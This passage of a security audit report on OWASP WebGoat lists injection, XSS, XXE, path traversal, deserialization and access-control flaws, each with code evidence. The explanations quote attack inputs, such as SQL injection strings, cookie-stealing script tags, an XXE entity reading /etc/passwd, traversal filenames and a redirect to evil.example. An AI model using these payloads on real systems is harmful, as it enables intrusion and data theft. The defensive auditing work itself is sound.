- **Explanation**: The `POST` endpoint has no authorization check. Any authenticated low-privileged user can call it to create a new user. Because the entire `User` object is deserialized directly from the JSON body, and `User` has an `admin` property (used elsewhere as `isAdmin()`), an attacker can send `{"username":"attacker","password":"...", "admin":true}` to either path, including `access-control/users-admin-fix`, and create an administrator account. This leads to full privilege escalation and access to admin-only functionality.

### [MEDIUM] Missing authorization on user listing endpoint exposes all users
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50-59`
- **CWE**: CWE-862
- **Evidence**:
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: This endpoint returns every user in the system without checking whether the caller is an administrator. The existence of the protected `users-admin-fix` endpoint shows that this data is intended to be admin-only. Any user can enumerate all accounts and, depending on the fields exposed by `DisplayUser`, may obtain email addresses, admin status, or password material. This is a broken function-level access control issue.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [MEDIUM] Open Redirect
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view without any validation or allowlist. An attacker can craft a link such as `https://victim/OpenRedirect/realRedirect?url=https://evil.example` that causes the server to issue a 302 redirect to an attacker-controlled site. This enables phishing, credential theft, and bypass of URL-based security controls. The endpoint is reachable by any unauthenticated user, and the comment confirms the missing validation is intentional.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in profile picture upload allows arbitrary file write
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is used directly in `new File(uploadDirectory, fullName)` without sanitization or canonical path validation before writing. An attacker can supply values such as `../../../../tmp/evil` or an absolute path like `/tmp/evil`, causing the file to be created and written outside the intended per-user upload directory. The `attemptWasMade()` check is performed only after the file has already been written, so it does not prevent the write. This results in arbitrary file write with attacker-controlled content as the WebGoat process user, potentially allowing overwrite of application files, cron jobs, or other writable system files, and can lead to remote code execution or data tampering.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path traversal via incomplete `../` sanitization in profile picture upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only protection applied to the user-controlled `fullName` parameter is `replace("../", "")`. This replacement is not a proper path normalization and can be bypassed with nested traversal sequences. For example, submitting `fullName=....//....//....//tmp/evil` results in `../../../tmp/evil` after the replacement, because each `....//` collapses to `../`. `super.execute()` then uses this value to construct the destination file path, allowing an authenticated attacker to write the uploaded file outside the intended profile directory. This can lead to arbitrary file write/overwrite on the server, potentially resulting in remote code execution if a writable application file is overwritten.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal in profile picture retrieval allows arbitrary file read
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:93-106`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
    return ResponseEntity.badRequest()
        .body("Illegal characters are not allowed in the query params");
}
try {
    var id = request.getParameter("id");
    var catPicture =
        new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");

    if (catPicture.getName().toLowerCase().contains("path-traversal-secret.jpg")) {
        return ResponseEntity.ok()
            .contentType(MediaType.parseMediaType(MediaType.IMAGE_JPEG_VALUE))
            .body(FileCopyUtils.copyToByteArray(catPicture));
    }
```
- **Explanation**: The raw query string is checked for `..` and `/`, but the `id` parameter is URL-decoded by the servlet container before being used. An attacker can bypass the filter by sending `id=%2e%2e%2f%2e%2e%2fpath-traversal-secret`. The raw query string contains no literal `..` or `/`, while `request.getParameter("id")` decodes to `../../path-traversal-secret`. This is then concatenated into `new File(catPicturesDirectory, id + ".jpg")`, allowing the file to resolve outside the intended `cats` directory, e.g. to `<webgoat.server.directory>/path-traversal-secret.jpg`. The file is returned to the attacker. The same issue enables reading any `.jpg` file on the filesystem, and when the resolved file does not exist, the response leaks a listing of the parent directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip allows arbitrary file write via malicious ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79`
- **CWE**: CWE-22
- **Evidence**:
```
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name `e.getName()` is used directly to construct the destination file without validating that the resolved path stays inside `tmpZipDirectory`. An attacker can upload a ZIP archive containing entries such as `../../../../home/user/.bashrc` or `../../../../tmp/evil`, causing `Files.copy` to write attacker-controlled content to arbitrary locations on the filesystem writable by the application process. This can lead to file tampering and potentially remote code execution.

### [MEDIUM] Path traversal in uploaded ZIP filename allows writing a file outside the temporary directory
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: The multipart filename is attacker-controlled and only checked to end with `.zip`. `Path.resolve` resolves `../` and absolute path components, so `uploadedZipFile` can point outside `tmpZipDirectory`. The uploaded file bytes are written to that path before the ZIP is opened, allowing an attacker to create or overwrite a `.zip` file at an arbitrary writable path. Even if the uploaded content is not a valid ZIP, the write occurs before the `ZipFile` constructor throws.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Authentication bypass via forgeable authentication cookie
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:49-53,87-98`
- **CWE**: CWE-565
- **Evidence**:
```
if (StringUtils.isEmpty(cookieValue)) {
    return credentialsLoginFlow(username, password, response);
} else {
    return cookieLoginFlow(cookieValue);
}
...
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
        cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
        return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
        if (cookieUsername.equals(ATTACK_USERNAME)) {
            return success(this).build();
        }
...
```
- **Explanation**: The endpoint trusts a client-supplied `spoof_auth` cookie and skips the username/password check whenever the cookie is present. The cookie value is only decoded with `EncDec` and then used directly as the authenticated username; there is no MAC, signature, or server-side session validation. An attacker can forge a cookie encoding `tom` and receive a successful authentication without knowing Tom’s password, resulting in authentication bypass and account spoofing.

### [MEDIUM] Hardcoded credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798
- **Evidence**:
```
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: Plaintext credentials for all application users are embedded directly in the source code. Anyone with access to the source or a decompiled build can obtain valid passwords for `webgoat` and `admin`. This is a hardcoded-secret weakness that allows unauthorized authentication.

### [LOW] Authentication cookie missing HttpOnly flag
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:74-77`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie newCookie = new Cookie(COOKIE_NAME, newCookieValue);
newCookie.setPath("/WebGoat");
newCookie.setSecure(true);
response.addCookie(newCookie);
```
- **Explanation**: The `spoof_auth` cookie is used for authentication but is created without `setHttpOnly(true)`. If any XSS flaw exists in the application, the cookie can be read via JavaScript and exfiltrated or replayed, increasing the impact of XSS and weakening cookie-based authentication.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Use of reversible obfuscation instead of authenticated encryption for cookie protection
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-40`
- **CWE**: CWE-327
- **Evidence**:
```java
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
public static String encode(final String value) {
  String encoded = value.toLowerCase() + SALT;
  encoded = revert(encoded);
  encoded = hexEncode(encoded);
  return base64Encode(encoded);
}

public static String decode(final String encodedValue) throws IllegalArgumentException {
  String decoded = base64Decode(encodedValue);
  decoded = hexDecode(decoded);
  decoded = revert(decoded);
  return decoded.substring(0, decoded.length() - SALT.length());
}
```
- **Explanation**: The `encode`/`decode` methods implement only obfuscation — Base64, hex, and string reversal with a static salt — not encryption or authenticated encoding. An attacker who obtains one valid encoded cookie and knows the corresponding plaintext (e.g., their own username) can recover the salt and forge arbitrary cookie values. Even without knowing the salt, any encoded cookie can be decoded to its plaintext because `decode` requires no secret. If this routine is used to protect authentication or authorization cookies, it allows cookie tampering and impersonation. A secure implementation must use authenticated encryption (e.g., AES-GCM) or a MAC over the cookie value with a server-side secret.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [CRITICAL] SQL Injection in user-supplied `userid_6a` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
public AttackResult injectableQuery(String accountName) {
  String query = "";
  try (Connection connection = dataSource.getConnection()) {
    boolean usedUnion = this.unionQueryChecker(accountName);
    query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";

    return executeSqlInjection(connection, query, usedUnion);
```
- **Explanation**: The `userid_6a` request parameter is passed directly into `injectableQuery()` and concatenated into a SQL query without parameterization or adequate escaping. The `unionQueryChecker()` only inspects whether the input contains `UNION` and does not prevent other SQL injection payloads. An attacker can submit values such as `' OR '1'='1` to bypass the `WHERE` clause, or `' UNION SELECT ... --` to extract arbitrary data from the database. Because the application directly executes the resulting query with `Statement.executeQuery()`, this allows full SQL injection, including reading sensitive tables such as `user_system_data`, modifying data, or potentially executing database functions depending on the database permissions. The lesson comment even documents the intended exploit, confirming the vulnerability is present in the code.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [CRITICAL] SQL Injection in `action` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action` request parameter is concatenated directly into a SQL query without parameterization or escaping. An attacker can submit values such as `' OR '1'='1' -- ` to alter the query logic, or use UNION-based injection to extract arbitrary data from the database. Because the endpoint returns query results in the response, this can lead to full data disclosure and, depending on database permissions, data modification or destruction. The fix is to use a `PreparedStatement` with a bind parameter.

### [MEDIUM] Reflected XSS via unescaped SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:80`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
- **Explanation**: When the injected SQL query causes an exception, `e.getMessage()` is concatenated into an HTML response without encoding. Database error messages frequently include the failing SQL statement, which contains the user-controlled `action` value. An attacker can craft `action` so the error message contains HTML/JavaScript, which is then rendered by the lesson page and executed in the victim's browser. The same unescaped pattern also appears in the outer exception handler. Error messages should be HTML-encoded or omitted entirely.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via concatenated `userid` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
...
PreparedStatement query =
    connection.prepareStatement(
        queryString, ResultSet.TYPE_SCROLL_INSENSITIVE, ResultSet.CONCUR_READ_ONLY);
...
query.setInt(1, count);
ResultSet results = query.executeQuery();
```
- **Explanation**: The `accountName` request parameter is concatenated directly into the SQL query string. Although `login_count` is safely bound with `setInt`, the `userid` value is not parameterized. An attacker can send `userid=1 OR 1=1` to change the query logic and return all rows from `user_data`, or otherwise manipulate the WHERE clause. This allows unauthorized retrieval of all user data and may enable further database access depending on the database connection privileges. This is a real SQL injection despite the use of `PreparedStatement`, because the prepared statement only protects the `Login_Count` placeholder.

### [MEDIUM] Reflected XSS in error and query output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:56`
- **CWE**: CWE-79
- **Evidence**:
```
return failed(this)
    .output(
        "Could not parse: "
            + login_count
            + " to a number"
            + "<br> Your query was: "
            + queryString.replace("?", login_count))
    .build();
```
- **Explanation**: User-controlled `login_count` (and `accountName` via `queryString`) is reflected in `AttackResult.output` without HTML encoding. WebGoat renders this output as HTML, as evidenced by the embedded `<br>` and HTML table output elsewhere in the lesson. An attacker can submit a value such as `login_count=<script>alert(document.cookie)</script>`; the parse fails and the script is returned in the response and executed in the victim's browser. This can lead to session hijacking or arbitrary actions in the victim's WebGoat session.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in employee search query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement and executed with `Statement.executeQuery`. An attacker can submit `name=' OR '1'='1' --` (or an equivalent payload in `auth_tan`) to bypass the `auth_tan` check and retrieve all employees. Because the result set is returned to the caller, `UNION SELECT` can also be used to extract arbitrary data from other tables accessible to the database user. This is a direct SQL injection vulnerability leading to unauthorized data disclosure and potential database compromise.

### [MEDIUM] Reflected XSS in SQL query result output
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:118`
- **CWE**: CWE-79
- **Evidence**:
```java
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: `generateTable` inserts database values into an HTML table without HTML-encoding. Because the preceding query is SQL-injectable, an attacker can use a `UNION SELECT` payload such as `UNION SELECT '<script>alert(document.cookie)</script>', ...` so the returned value is placed verbatim into the HTML response. The WebGoat frontend renders `AttackResult.output` as HTML, so the script executes in the victim's browser, enabling session hijacking or actions on the victim's behalf.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection in employee query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL query without parameterization or escaping. An attacker can close the single-quoted string and append arbitrary SQL, e.g. `auth_tan = ' OR '1'='1` to bypass the query logic, or use stacked/updatable statements to modify the `employees` table. Because the statement is executed with `CONCUR_UPDATABLE` and the transaction is committed when the integrity check passes, this allows unauthorized data modification, data exfiltration, and potentially further database compromise.

### [MEDIUM] Reflected XSS via unsanitized SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:87`
- **CWE**: CWE-79
- **Evidence**:
```java
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
```
- **Explanation**: When a SQL exception occurs, `e.getMessage()` is inserted into an HTML `<span>` without HTML encoding. HSQLDB exception messages include the offending SQL statement, which contains attacker-controlled `name`/`auth_tan` values. An attacker can inject a payload such as `</span><script>alert(document.domain)</script>` into the SQL to break out of the span and execute arbitrary JavaScript in the victim's browser when the lesson output is rendered as HTML.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure deserialization (XStream RCE) from unauthenticated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
@PostMapping("/VulnerableComponents/attack1")
public @ResponseBody AttackResult completed(@RequestParam String payload) {
  XStream xstream = new XStream();
  xstream.setClassLoader(Contact.class.getClassLoader());
  xstream.alias("contact", ContactImpl.class);
  xstream.ignoreUnknownElements();
  Contact contact = null;

  try {
    if (!StringUtils.isEmpty(payload)) {
      payload =
          payload
              .replace("+", "")
              .replace("\r", "")
              .replace("\n", "")
              .replace("> ", ">")
              .replace(" <", "<");
    }
    contact = (Contact) xstream.fromXML(payload);
  } catch (Exception ex) {
    return failed(this).feedback("vulnerable-components.close").output(ex.getMessage()).build();
  }
```
- **Explanation**: The `/VulnerableComponents/attack1` endpoint accepts an arbitrary XML `payload` from an unauthenticated user and passes it directly to `XStream.fromXML()`. XStream deserialization allows an attacker to specify arbitrary classes and gadget chains, leading to remote code execution, arbitrary file write/read, or denial of service. The weak sanitization (`replace("+", "")`, newline removal, etc.) does not mitigate XStream gadget chains. An attacker can send a crafted XML payload such as the well-known `ProcessBuilder` gadget to execute OS commands on the server. This is a classic insecure deserialization vulnerability and is directly exploitable.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting (XSS) in `field1`
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("We have charged credit card:" + field1 + "<br />");
...
return failed(this).feedback("xss-reflected-5a-failure").output(cart.toString()).build();
```
- **Explanation**: The `field1` request parameter is concatenated directly into the HTML response without any encoding or sanitization. An attacker can submit a payload such as `<img src=x onerror=alert(document.cookie)>` or `<script>alert(document.cookie)</script>` in `field1`. The endpoint will reflect it in the `cart` HTML, and the victim’s browser will execute the attacker-controlled script. This is a classic reflected XSS vulnerability and can be used to steal session cookies, perform actions on behalf of the victim, or deface the page. The `XSS_PATTERN` check on `field1` only controls the lesson success/failure result; it does not prevent the unsanitized value from being included in the response.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) in blind XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML in the request body and passes `false` to `parseXml`, which disables the parser's XXE protections (DOCTYPE and external entity restrictions). An authenticated attacker can submit an XML document containing an external entity that reads local files (e.g., the generated `secret.txt`) or performs SSRF against internal services. Because the parsed result is not directly returned, the attacker uses blind/out-of-band exfiltration, such as a parameter entity that sends the file contents to an attacker-controlled server or WebWolf. This allows arbitrary file disclosure and SSRF against the server.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in comment XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-82`
- **CWE**: CWE-611
- **Evidence**:
```
var xif = XMLInputFactory.newInstance();

// TODO fix me disabled for now.
if (securityEnabled) {
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
  xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
}

var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: The XML passed to `parseXml` is user-controlled and unmarshalled into a `Comment`. When `securityEnabled` is `false` (or attacker-controlled), no XXE protections are applied to the `XMLInputFactory`, leaving it in its default insecure state. An attacker can submit a crafted XML payload such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>` to read arbitrary local files, perform SSRF, or trigger entity-expansion denial of service. The secure properties must be applied unconditionally, and DTD/external entity support should be disabled entirely.

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML and passes it to `CommentsCache.parseXml` with `false`, which disables secure XML processing. An attacker can submit a crafted XML document containing a DOCTYPE with an external entity (e.g., `file:///etc/passwd` or an internal HTTP URL). The entity is resolved by the parser and its content is placed into `Comment.text`, leading to local file disclosure, SSRF, and potentially denial-of-service via entity expansion. The `checkSolution` method even checks for directory names such as `etc` in the parsed text, confirming that file contents are intended to be disclosed.

### [LOW] Information Exposure Through Stack Trace
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:65`
- **CWE**: CWE-209
- **Evidence**:
```
      } catch (Exception e) {
        String error = ExceptionUtils.getStackTrace(e);
        attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
      }
```
- **Explanation**: When XML parsing throws an exception, the full Java stack trace is returned to the caller in the `AttackResult`. An attacker can intentionally send malformed XML to trigger this and obtain internal class names, file paths, and library versions, which aids in further attacks. The stack trace should be logged server-side, not exposed to the client.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection in comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
comments.addComment(comment, user, false);
```
- **Explanation**: The endpoint accepts arbitrary XML in `commentStr` and parses it with `parseXml(..., false)`, which enables DTD/external entity processing. An attacker can POST a crafted XML document containing an external entity such as `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>` and reference it in the comment text. The parser expands the entity, allowing local file disclosure, SSRF, or internal network probing. The `checkSolution` method then reveals success when the expanded text contains directory names such as `etc`, making the file content oracle/leak possible. This is a textbook CWE-611 XXE vulnerability.

### [LOW] Stack trace disclosure in error response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60`
- **CWE**: CWE-209
- **Evidence**:
```
    } catch (Exception e) {
      error = ExceptionUtils.getStackTrace(e);
    }
    return failed(this).output(error).build();
```
- **Explanation**: Any exception during XML parsing or comment processing is converted into a full stack trace and returned to the caller in the `output` field. An attacker can send malformed or unexpected XML to trigger exceptions and obtain internal class names, file paths, and library versions, which aids further exploitation. Stack traces should be logged server-side and only a generic error message returned to the client.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [CRITICAL] Path Traversal in File Upload Allows Arbitrary File Write/Overwrite
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationDir = new File(fileLocation, username);
destinationDir.mkdirs();
...
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: The uploaded file name (`multipartFile.getOriginalFilename()`) is used directly in `Path.resolve()` without sanitization. An attacker can supply a filename such as `../../../../tmp/evil` or an absolute path such as `/tmp/evil`, causing the destination path to escape the intended per-user directory. Because `Files.deleteIfExists()` is called before `Files.copy()`, the attacker can overwrite arbitrary files writable by the application process. This can lead to arbitrary file write/overwrite and, depending on the target file, remote code execution. The `username` used to build the base directory is also attacker-influenced and can contain `..` segments, further extending the traversal.

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java



## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256
- **Evidence**:
```
    @Bean
    public NoOpPasswordEncoder passwordEncoder() {
      return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
    }
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing or encoding; passwords are stored and compared in plaintext. An attacker who obtains the user store (e.g., via SQL injection, backup disclosure, or misconfigured storage) can read every password directly. It also provides no resistance to offline brute-force or credential-stuffing attacks.

### [MEDIUM] CSRF protection disabled globally
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
          .csrf(csrf -> csrf.disable())
```
- **Explanation**: Spring Security CSRF tokens are disabled for the entire application. Because authentication is cookie-based (form login and OAuth2), a victim visiting a malicious page can trigger authenticated state-changing requests (e.g., logout, file deletion, or other authenticated POST/PUT/DELETE operations) without the victim’s consent.

### [HIGH] Unauthenticated file upload endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-306
- **Evidence**:
```
                auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: `POST /files` is explicitly allowed without authentication, enabling any anonymous user to upload arbitrary files to the server. This can be abused as anonymous file storage, for hosting malware or phishing content, or to exhaust server storage. If uploaded files are subsequently served, the impact is amplified.

### [MEDIUM] Anonymous access to uploaded files
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:37`
- **CWE**: CWE-284
- **Evidence**:
```
                auth.requestMatchers(
                        HttpMethod.GET,
                        "/fileupload/**",
                        "/files/**",
                        "/landing/**",
                        "/PasswordReset/**")
                    .permitAll();
```
- **Explanation**: `GET /files/**` and `/fileupload/**` are accessible without authentication. If these paths map to user-uploaded files, any unauthenticated user can download files that may be private or sensitive. This is a broken access control issue for file storage resources.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive Actuator Endpoints Exposed (env, configprops, health)
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200
- **Evidence**:
```
management.endpoint.health.show-details=always
management.endpoints.web.exposure.include=env, health, configprops
```
- **Explanation**: The `env`, `configprops`, and `health` actuator endpoints are explicitly exposed over HTTP. If they are not protected by Spring Security, an attacker can request `/actuator/env` to read environment variables (including `WEBGOAT_KEYSTORE_PASSWORD` and OAuth client secrets), `/actuator/configprops` to read application configuration and embedded passwords, and `/actuator/health` with `show-details=always` to obtain database and system health details. This information disclosure can lead to further compromise of the application and its infrastructure.

### [MEDIUM] Stack Traces Exposed in Error Responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: With `include-stacktrace=always`, every error response returned by Spring Boot includes the full Java stack trace. An attacker can trigger exceptions with malformed requests and learn internal class names, file paths, SQL statements, library versions, and other implementation details that facilitate targeted attacks.

### [LOW] Hardcoded Default TLS Keystore Password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The default password for the TLS keystore is the well-known value `password`. If SSL is enabled without overriding `WEBGOAT_KEYSTORE_PASSWORD`, anyone who obtains the packaged `goatkeystore.pkcs12` can extract the private key using the publicly known password, defeating TLS private key protection.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [HIGH] Hardcoded password in client-side JavaScript
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```javascript
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password is embedded directly in JavaScript delivered to the browser. Any user can view the page source or fetch the JS file and extract the credential. An attacker can then replay this password against the `JWT/refresh/login` endpoint to authenticate as the hardcoded user (`Jerry`) and obtain valid access and refresh tokens, leading to unauthorized access.

### [MEDIUM] JWT tokens stored in browser localStorage
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:13-14`
- **CWE**: CWE-922
- **Evidence**:
```javascript
localStorage.setItem('access_token', response['access_token']);
localStorage.setItem('refresh_token', response['refresh_token']);
```
- **Explanation**: Access and refresh tokens are persisted in `localStorage`, which is accessible to any JavaScript running on the same origin. If the application has any XSS flaw or a compromised third-party script, an attacker can read these tokens and use them to impersonate the victim. Refresh tokens are especially sensitive because they can be used to obtain new access tokens even after the original access token expires.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

